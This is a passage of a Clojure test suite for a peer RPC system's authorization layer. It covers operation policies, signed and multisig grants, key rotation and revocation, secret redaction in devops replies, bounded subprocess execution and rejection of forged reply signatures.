          a-stale (deliver-envelopes (:state r-stale) (:sk alice) (hub-common/fx-envelopes b-stale) {:now-ms 1000010})
          get-rpc-evt #(some (fn [e] (when (= "peer-rpc-response" (get e "event")) e)) (hub-common/fx-stdout-events %))]
      (is (and (and (empty? (:inbox (:state b-deny)))
                    (= "peer-rpc-op-denied" (get (get-rpc-evt a-deny) "error"))
                    (= 100 (get-in (get-rpc-evt a1) ["result" :finalized-epoch]))
                    (= 123 (get (get-rpc-evt a2) "result"))
                    (= "sci-eval-forbidden-symbol" (get (get-rpc-evt a3) "error"))
                    (= {:spawned true :agent "demo"} (get (get-rpc-evt a4) "result"))
                    (= "peer-rpc-op-denied" (get (get-rpc-evt a5) "error"))
                    (= 1 (get-in (:state a-unsol) [:diagnostics :peer-rpc-unsolicited-response])))
               (= ["peer-rpc-grant-expired" "peer-rpc-stale-timestamp"]
                  [(get (get-rpc-evt a-exp) "error") (get (get-rpc-evt a-stale) "error")])
               (= 1750000900000 (get-in (:state (hub-dispatch/handle-command (:state bob) {"cmd" "rpc-policy" "peer" (:pk alice) "allow" "status" "ttl_ms" 900000} (:sk bob) {:now-ms 1750000000000}))
                                        [:peer-rpc-state :policy :peers (:pk alice) :expires-at-ms]))))))

  (testing "Live E2EE DevOps replay invokes host executor 1x total with secret redaction + CLI/flag/statusz parity"
    (let [{:keys [session-id alice bob]} (establish-e2ee-session (env2-h/make-peer-node 51 200) (env2-h/make-peer-node 52 200))
          b-grant (hub-dispatch/handle-command (hub-ops/enable-peer-devops-admin-policy (:state bob))
                                               {"cmd" "rpc-policy" "peer" (:pk alice) "allow" "devops/service-restart,devops/disk-free" "tier" "devops-admin" "now_ms" 1000010} (:sk bob))
          exec-count (atom 0)
          r1 (hub-dispatch/handle-command (:state alice) {"cmd" "rpc" "session_id" session-id "op" "devops/service-restart" "payload" "{:service \"bitecho-validator\" :idempotency-key \"idem-restart-42\"}" "req_id" "req-devops-42" "now_ms" 1000020} (:sk alice))
          b1 (deliver-envelopes (:state b-grant) (:sk bob) (hub-common/fx-envelopes r1))
          exec-evt1 (some #(when (= "peer-rpc-exec-request" (get % "event")) %) (hub-common/fx-stdout-events b1))
          _ (swap! exec-count inc)
          b1-resp (hub-dispatch/handle-command (:state b1) {"cmd" "rpc-respond" "session_id" (get exec-evt1 "session_id") "req_id" (get exec-evt1 "req_id") "op" (get exec-evt1 "op") "ok" true "result" {:status "restarted" :output "ok passphrase=TOPSECRET123"} "now_ms" 1000025} (:sk bob))
          a1 (deliver-envelopes (:state r1) (:sk alice) (hub-common/fx-envelopes b1-resp))
          r2 (hub-dispatch/handle-command (:state a1) {"cmd" "rpc" "session_id" session-id "op" "devops/service-restart" "payload" "{:service \"bitecho-validator\" :idempotency-key \"idem-restart-42\"}" "req_id" "req-devops-42" "now_ms" 1000030} (:sk alice))
          b2 (deliver-envelopes (:state b1-resp) (:sk bob) (hub-common/fx-envelopes r2))
          a2 (deliver-envelopes (:state r2) (:sk alice) (hub-common/fx-envelopes b2))
          res2 (some #(when (= "peer-rpc-response" (get % "event")) %) (hub-common/fx-stdout-events a2))
          spec (get (into {} (map (juxt :flag identity)) flags/flag-registry) "--enable-peer-devops-admin")]
      (is (and (and (= 1 @exec-count)
                    (nil? (some #(when (= "peer-rpc-exec-request" (get % "event")) %) (hub-common/fx-stdout-events b2)))
                    (some? (some #(when (= "peer-rpc-devops-cached-replay" (get % "event")) %) (hub-common/fx-stdout-events b2)))
                    (= "restarted" (get-in res2 ["result" :status]))
                    (not (str/includes? (str (get-in res2 ["result" :output])) "TOPSECRET123"))
                    (= ["rpc" "nexus" "status"] (mapv #(get (:cmd-map (cli/parse-cli-command ["rpc" "--peer" "nexus" "--op" "status"])) %) ["cmd" "peer" "op"]))
                    (= ["repl" "(repl/epoch)"] (mapv #(get (:cmd-map (cli/parse-cli-command ["repl" "--session-id" "s-1" "--expr" "(repl/epoch)"])) %) ["cmd" "expr"])))
               (= [false true] [(boolean (:enable-peer-devops-admin? (args/parse-light-node-args ["serve"] {})))
                                (boolean (:enable-peer-devops-admin? (args/parse-light-node-args ["serve" "--enable-peer-devops-admin"] {})))])
               (= [:enable-peer-devops-admin? false true true :enforcing]
                  [(:config-key spec) (:default spec) (:security-relevant? spec) (:wired? spec) (:status spec)])
               (= [false true]
                  [(get-in (server-shared/build-full-node-statusz-payload {:cfg (server-shared/parse-window1-pqc-cli-flags [])}) [:security_flags "peer_devops_admin_enabled"])
                   (get-in (server-shared/build-full-node-statusz-payload {:cfg (server-shared/parse-window1-pqc-cli-flags ["--enable-peer-devops-admin"])}) [:security_flags "peer_devops_admin_enabled"])]))))))

;; =============================================================================
;; 4. Gate HH-4a / HH-4b PQC Rotation, Grant-v1, Session Forwarding & Subprocess
;; =============================================================================

(deftest pqc-devops-grant-v1-sticky-latch-and-subprocess-test
  (testing "Sticky latch clear on reboot, rotation alias, revocation, 0x03/0x04 :grant-v1 & session forwarding"
    (let [st-on (hub-ops/enable-peer-devops-admin-policy {:peer-rpc-state (peer-rpc/init-peer-rpc-server-state)} true)
          st-off (hub-ops/enable-peer-devops-admin-policy st-on false)
          prov (pqc/default-mldsa65-provider)
          gen-cid "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"
          net-uri "bitecho://devnet"
          issuer-03 (mk-dsa "hh4a-issuer-03")
          caller-03 (mk-dsa "hh4a-caller-03")
          other-03 (mk-dsa "hh4a-other-03")
          ms-kps (mapv #(pqc/mldsa65-keygen-deterministic (crypto/sha256 (fressian/utf8->bytes (str "hh4a-ms-" %)))) [1 2 3])
          ms-res (principal/build-mldsa65-multisig-descriptor 2 (mapv :public-key ms-kps))
          ms-pid (:principal-id ms-res)
          rot-reg {:prev->new {pk-admin {:v1-id (:principal-id caller-03) :epoch 10}}
                   :new->prev {(:principal-id caller-03) {:prev-id pk-admin :epoch 10}}}
          pol (peer-rpc/init-peer-rpc-policy {:enable-peer-devops-admin? true
                                              :peers {pk-admin {:allow #{:devops/service-status :sci-eval} :sci-tier :devops-admin}
                                                      pk-peer2 {:allow #{:devops/service-status} :sci-tier :devops-admin}}})
          g03 (:grant (grant/issue-peer-rpc-grant issuer-03 {:grant/issuer (:principal-id issuer-03) :grant/subject (:principal-id caller-03) :grant/network-uri net-uri :grant/genesis-cid gen-cid :grant/subnet "bitecho.org/dev" :grant/ops #{:devops/service-status :devops-admin} :grant/budget {:kind :none} :grant/not-before 1 :grant/expires 100} prov))
          g04-base {:bitecho/type :grant-v1 :grant/kind :peer-rpc :grant/issuer ms-pid :grant/subject (:principal-id caller-03) :grant/network-uri net-uri :grant/genesis-cid gen-cid :grant/subnet "bitecho.org/dev" :grant/ops #{:devops/service-status} :grant/budget {:kind :none} :grant/not-before 1 :grant/expires 100 :grant/depth 0}
          g04-sb (:bytes (principal/signing-bytes "bitecho-grant-v1" net-uri (grant/canonical-grant-body g04-base)))
          g04 (assoc g04-base :grant/id (grant/grant-id g04-base)
                     :grant/proof (grant/normalize-proof-hex {:principal-id ms-pid :signer-alg :multisig-mldsa65 :multisig-descriptor (:descriptor ms-res)
                                                              :member-proofs (mapv #(:proof (principal/sign-principal-proof {:signer-alg :mldsa65 :signer-pk (:public-key %) :signer-sk (:private-key %) :context :grant} g04-sb prov)) (take 2 ms-kps)) :context :grant}))
          g03-json {"bitecho/type" "grant-v1" "grant/id" (:grant/id g03) "grant/kind" "peer-rpc" "grant/issuer" (:grant/issuer g03) "grant/subject" (:grant/subject g03) "grant/network_uri" (:grant/network-uri g03) "grant/genesis_cid" (:grant/genesis-cid g03) "grant/subnet" (:grant/subnet g03) "grant/ops" ["devops/service-status" "devops-admin"] "grant/budget" {"kind" "none"} "grant/not_before" 1 "grant/expires" 100 "grant/depth" 0 "grant/proof" (:grant/proof g03)}
          pol-req (assoc pol :require-grant? true)
          ctx {:authenticated-sender (:principal-id caller-03) :op :devops/service-status :rotation-registry rot-reg :trust-anchors #{(:principal-id issuer-03) ms-pid} :current-epoch 50 :require-pqc? true :network-uri net-uri :genesis-cid gen-cid :dsa-provider prov}
          base-st (-> (hub-pers/init-light-state {:pubkey-hex pk-admin} {:epoch 50 :economy-enabled? false})
                      (assoc :finalized-epoch 50 :epoch 50 :network-uri net-uri :network-genesis-cid gen-cid :trusted-dac-anchors #{(:principal-id issuer-03)} :require-pqc? true
                             :peer-rpc-state (peer-rpc/init-peer-rpc-server-state {:policy {:enable-peer-devops-admin? true :peers {(:principal-id caller-03) {:allow #{:devops/service-status} :sci-tier :devops-admin}}}})))
          frame {:bitecho/type :peer-rpc-req :req-id "req-hh4b-l2-1" :op :devops/service-status :payload {:service "bitecho-validator"} :grant g03 :ts-ms 1000000}
          send-stub (fn [st _ _] [st []])
          captured (atom [])
          dummy-grant {:bitecho/type :grant-v1 :grant/id "g-w1-1" :grant/kind :peer-rpc}
          send-opts {:send-fn (fn [s cmd _] (swap! captured conj (get cmd "payload_hex")) [s [{:fx/type :fx/emit :channel :reply :op :reply :payload {"ok" true}}]])
                     :correlate-ops {:ensure-fn (constantly {:pending {} :generation 1}) :sync-fn (fn [s _] s) :transition-fn (fn [c _] [c [{:fx/type :fx/send}]])}}]
      (is (and (true? (get-in st-on [:peer-rpc-state :policy :enable-peer-devops-admin?]))
               (false? (get-in st-off [:peer-rpc-state :policy :enable-peer-devops-admin?]))
               (false? (get-in st-off [:peer-rpc-state :policy :enable-devops-admin?]))
               (true? (:ok? (peer-rpc/authorize-peer-rpc pol {:authenticated-sender (:principal-id caller-03) :op :devops/service-status :rotation-registry rot-reg})))
               (= :peer-rpc-grant-required (:error (peer-rpc/authorize-peer-rpc pol ctx)))
               (true? (:ok? (peer-rpc/authorize-peer-rpc pol (assoc ctx :grant g03))))
               (true? (:ok? (peer-rpc/authorize-peer-rpc pol (assoc ctx :grant g04))))
               (= :pqc-identity-required (:error (peer-rpc/authorize-peer-rpc pol (assoc ctx :authenticated-sender pk-peer2))))
               (= :pqc-identity-required (:error (peer-rpc/authorize-peer-rpc pol {:authenticated-sender pk-admin :op :sci-eval :require-pqc-identity? true})))
               (true? (:ok? (peer-rpc/authorize-peer-rpc pol (assoc ctx :authenticated-sender pk-admin :grant g03))))
               (= :peer-rpc-grant-required (:error (peer-rpc/authorize-peer-rpc pol (assoc ctx :authenticated-sender pk-admin))))
               (= :peer-revoked (:error (peer-rpc/authorize-peer-rpc pol {:authenticated-sender (:principal-id caller-03) :op :devops/service-status :rotation-registry rot-reg :revocation-ids #{(:principal-id caller-03)}})))
               (= :peer-revoked (:error (peer-rpc/authorize-peer-rpc pol {:authenticated-sender (:principal-id caller-03) :op :devops/service-status :rotation-registry rot-reg :revocation-ids #{pk-admin}})))
               (true? (:ok? (peer-rpc/authorize-peer-rpc pol-req (assoc ctx :grant g03-json))))
               (false? (:ok? (peer-rpc/authorize-peer-rpc pol-req (assoc ctx :grant (assoc g03 :grant/expires 999)))))
               (false? (:ok? (peer-rpc/authorize-peer-rpc pol-req (assoc ctx :grant g03 :current-epoch 101))))
               (false? (:ok? (peer-rpc/authorize-peer-rpc (assoc-in pol-req [:peers (:principal-id other-03)] {:allow #{:devops/service-status}}) (assoc ctx :authenticated-sender (:principal-id other-03) :grant g03))))))
      (let [stdout-of (fn [[_ fx]] (keep #(when (and (= :fx/emit (:fx/type %)) (= :stdout (:channel %))) (:event %)) fx))]
        (is (and (some #(= "peer-rpc-exec-request" (get % "event")) (stdout-of (hub-ops/handle-peer-rpc-frame-in-session base-st "sess-1" (:principal-id caller-03) 1 frame nil nil {:now-ms 1000000} {:send-fn send-stub})))
                 (some #(= "peer-rpc-denied" (get % "event")) (stdout-of (hub-ops/handle-peer-rpc-frame-in-session (assoc base-st :network-uri "bitecho://wrong-net") "sess-1" (:principal-id caller-03) 1 frame nil nil {:now-ms 1000000} {:send-fn send-stub})))
                 (some #(= "peer-rpc-denied" (get % "event")) (stdout-of (hub-ops/handle-peer-rpc-frame-in-session (assoc base-st :network-genesis-cid "dddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddd") "sess-1" (:principal-id caller-03) 1 frame nil nil {:now-ms 1000000} {:send-fn send-stub}))))))
      (doseq [[rid k] [["req-w1-1" "grant"] ["req-w1-2" "grant_v1"]]]
        (hub-ops/exec-peer-rpc-send {:sessions {"sess-w1" {:state "open" :peer pk-peer2}}} {"session_id" "sess-w1" "op" "devops/service-status" "now_ms" 1000000 "req_id" rid k dummy-grant} nil send-opts))
      (is (= [dummy-grant dummy-grant] (mapv #(:grant (peer-rpc/decode-peer-rpc-v2-bytes (fressian/hex->bytes %))) @captured)))))

  #?(:clj
     (testing "JVM run-bounded-devops-process!: drains >128 KiB without deadlock, scrubs env & finishes < 4s with grandchild FD open"
       (let [r-big (light-node/run-bounded-devops-process! {:bin "/usr/bin/head" :argv ["-c" "131072" "/dev/zero"] :timeout-ms 5000 :max-bytes 4096})
             r-env (light-node/run-bounded-devops-process! {:bin "/usr/bin/env" :argv [] :timeout-ms 5000 :max-bytes 4096})
             t0 (System/currentTimeMillis)
             r-gc (light-node/run-bounded-devops-process! {:bin "/bin/sh" :argv ["-c" "echo parent-done; (sleep 5) &"] :timeout-ms 5000 :max-bytes 4096})
             elapsed (- (System/currentTimeMillis) t0)]
         (is (and (and (true? (:ok? r-big)) (= 4096 (count (:output r-big))))
                  (and (true? (:ok? r-env)) (str/includes? (:output r-env) "PATH=") (not (str/includes? (:output r-env) "BITECHO_")))
                  (and (true? (:ok? r-gc)) (< elapsed 4000) (str/includes? (str (:output r-gc)) "parent-done"))))))))

(defspec ^{:fast true
           :doc "BIP-073 §4.5: devops-idempotency-cache-key normalizes peer (or :global), op, and trims idempotency-key."}
  prop-devops-idempotency-cache-key-canonical 30
  (prop/for-all [k (gen/not-empty gen/string-alphanumeric)
                 op (gen/elements [:devops/service-status "devops/service-status"])]
                (let [pk (apply str (repeat 64 "a"))]
                  (and (= [:global :devops/service-status k]
                          (peer-rpc/devops-idempotency-cache-key nil op (str "  " k "  ")))
                       (= [pk :devops/service-status k]
                          (peer-rpc/devops-idempotency-cache-key (str/upper-case pk) op k))))))

(defspec ^{:doc "BIP-075A (Lumen 1099 L1): :rpc/reply verifies responder signature fail-closed when present while accepting legacy unsigned N-1 replies."}
  prop-bip075a-rpc-reply-optional-sig-verification 10
  (prop/for-all [n (gen/choose 1 5000)]
                (let [kp (pqc/mldsa65-keygen-deterministic (env2-h/det-bytes-32 (str "rep-" n)))
                      pid (:principal-id (principal/derive-principal-id :mldsa65 (:public-key kp)))
                      sg {:signer-alg :mldsa65 :signer-pk (:public-key kp) :signer-sk (:private-key kp)}
                      rid (str "req-" n)
                      uns {:v 2 :t :rpc/reply :id rid :net env2/default-net-uri :to {:kind :peer :id "client"}
                           :body {:in-reply-to rid :op :ping :ok? true :data {:n n}}}
                      signed (:envelope (env2/sign-envelope-v2 (assoc uns :from pid) sg))
                      tampered (assoc-in signed [:body :data :n] (inc n))
                      forged (assoc-in signed [:proof :sig] (apply str (repeat (count (get-in signed [:proof :sig])) "0")))
                      bs #(env2/canonical-envelope-v2-bytes %)
                      d1 #(transport-rpc/decode-rpc-res-wire (bs %))
                      d2 #(peer-rpc/decode-peer-rpc-v2-bytes (bs %))]
                  (and (= {:n n} (:data (d1 uns)) (:data (d1 signed)) (:result (d2 uns)) (:result (d2 signed)))
                       (every? nil? [(d1 tampered) (d1 forged) (d2 tampered) (d2 forged)])))))
